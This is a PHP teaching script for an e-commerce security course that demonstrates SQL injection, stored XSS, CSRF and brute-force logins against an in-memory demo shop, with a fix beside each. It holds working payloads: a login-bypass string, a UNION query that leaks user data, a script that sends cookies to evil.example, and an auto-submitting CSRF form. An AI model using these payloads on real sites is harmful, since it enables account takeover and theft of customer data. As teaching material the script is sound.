<?php
// Course: CSC381 E-Commerce
// Unit 5: Security in E-Commerce - Client and server security, data transaction security
// Shows three common attacks on a shop and their fixes, side by side:
//   SQL injection (string-built SQL vs prepared statements), cross-site scripting
//   (raw output vs htmlspecialchars + Content-Security-Policy) and cross-site request
//   forgery (no token vs a per-session CSRF token), plus brute-force login throttling.
// Run: php ec_web_security_threats.php   (uses SQLite in memory)

$pdo = new PDO('sqlite::memory:', null, null, [PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION, PDO::ATTR_DEFAULT_FETCH_MODE => PDO::FETCH_ASSOC]);
$pdo->exec("CREATE TABLE users (id INTEGER PRIMARY KEY, email TEXT, password TEXT, role TEXT);
            INSERT INTO users (email, password, role) VALUES ('admin@shop.np', 'x', 'admin'), ('ram@mail.np', 'y', 'customer');
            CREATE TABLE products (id INTEGER PRIMARY KEY, name TEXT, price REAL);
            INSERT INTO products (name, price) VALUES ('Mouse', 1200), ('Keyboard', 6500);");

// ================= 1. SQL injection =================
echo "1. SQL INJECTION\n";
$input = "' OR 1=1 --";                                    // typed into the login form's email box
$sql = "SELECT * FROM users WHERE email = '$input' AND password = 'anything'";
echo "   Vulnerable query: $sql
";
$rows = $pdo->query($sql)->fetchAll();                     // "--" turned the password check into a comment
echo "   -> returns ", count($rows), " users: logged in as {$rows[0]['email']} without a password!
";

$search = "x' UNION SELECT id, email, role FROM users --";  // typed into the product search box
$leak = $pdo->query("SELECT id, name, price FROM products WHERE name LIKE '%$search%'")->fetchAll();
echo "   Product search with UNION injection leaks: ", implode(', ', array_column($leak, 'name')), "\n";

$st = $pdo->prepare('SELECT * FROM users WHERE email = ? AND password = ?');
$st->execute([$input, 'anything']);
echo "   FIX prepared statement: ", count($st->fetchAll()), " rows (input is data, never SQL)\n";
$st = $pdo->prepare('SELECT id, name, price FROM products WHERE name LIKE ?');
$st->execute(["%$search%"]);
echo "   FIX prepared search   : ", count($st->fetchAll()), " rows\n";

// ================= 2. Cross-site scripting (XSS) =================
echo "\n2. CROSS-SITE SCRIPTING (XSS)\n";
$review = '<script>fetch("https://evil.example/steal?c="+document.cookie)</script>Great product!';
echo "   Stored review shown raw   : <div class=\"review\">$review</div>\n";
echo "     -> every visitor's browser runs the script and sends its session cookie away\n";
echo "   FIX htmlspecialchars      : <div class=\"review\">", htmlspecialchars($review, ENT_QUOTES, 'UTF-8'), "</div>\n";
echo "   Extra layers (send as HTTP headers):\n";
echo "     Content-Security-Policy: default-src 'self'; script-src 'self'\n";
echo "     Set-Cookie: PHPSESSID=...; HttpOnly; Secure; SameSite=Lax   (JavaScript cannot read it)\n";
$url = 'javascript:alert(1)';
echo "   Links need checking too: href=\"$url\" -> allowed? ",
    preg_match('~^https?://~i', $url) ? 'yes' : 'no (only http/https URLs accepted)', "\n";

// ================= 3. Cross-site request forgery (CSRF) =================
echo "\n3. CROSS-SITE REQUEST FORGERY (CSRF)\n";
echo "   A page on evil.example contains:\n",
     "     <form action=\"https://shop.np/account/email\" method=\"post\"><input name=\"email\" value=\"attacker@evil.example\"></form>\n",
     "     <script>document.forms[0].submit()</script>\n",
     "   The victim's browser sends the shop's session cookie with it, so the shop sees a logged-in user.\n";
$_SESSION = ['csrf' => bin2hex(random_bytes(16))];
function csrfValid(?string $sent): bool { return is_string($sent) && hash_equals($_SESSION['csrf'], $sent); }
echo "   FIX: every form includes a secret token from the session; the attacker cannot read it.\n";
echo "     request from our own form  (correct token): ", csrfValid($_SESSION['csrf']) ? 'accepted' : 'rejected', "\n";
echo "     request from evil.example  (no token)     : ", csrfValid(null) ? 'accepted' : 'rejected', "\n";
echo "     request with a guessed token              : ", csrfValid(str_repeat('0', 32)) ? 'accepted' : 'rejected', "\n";

// ================= 4. Brute-force password guessing =================
echo "\n4. BRUTE FORCE / CREDENTIAL STUFFING\n";
$attempts = [];
function allowLogin(array &$attempts, string $ip, int $now, int $max = 5, int $window = 300): bool
{
    $attempts[$ip] = array_filter($attempts[$ip] ?? [], fn($t) => $t > $now - $window);   // keep the last 5 minutes
    if (count($attempts[$ip]) >= $max) return false;
    $attempts[$ip][] = $now;
    return true;
}
$t0 = 1_700_000_000;
$results = [];
for ($i = 0; $i < 7; $i++) {
    $results[] = allowLogin($attempts, '203.0.113.9', $t0 + $i) ? 'try' : 'BLOCKED';
}
echo "   7 rapid failed logins from one IP: ", implode(' ', $results), "\n";
echo "   after 5 minutes: ", allowLogin($attempts, '203.0.113.9', $t0 + 400) ? 'allowed again' : 'still blocked', "\n";
echo "   Also: password_hash() (slow hashes), 2FA, CAPTCHA after failures, alerts on new devices.\n";

// ================= 5. Data in transit =================
echo "\n5. DATA TRANSACTION SECURITY\n";
echo "   Serve every page over HTTPS (SSL/TLS) and add: Strict-Transport-Security: max-age=31536000\n";
echo "   Never store card numbers: use the gateway's tokens; mask them in logs: ",
    preg_replace('/\d(?=\d{4})/', '*', '4111111111111111'), "\n";
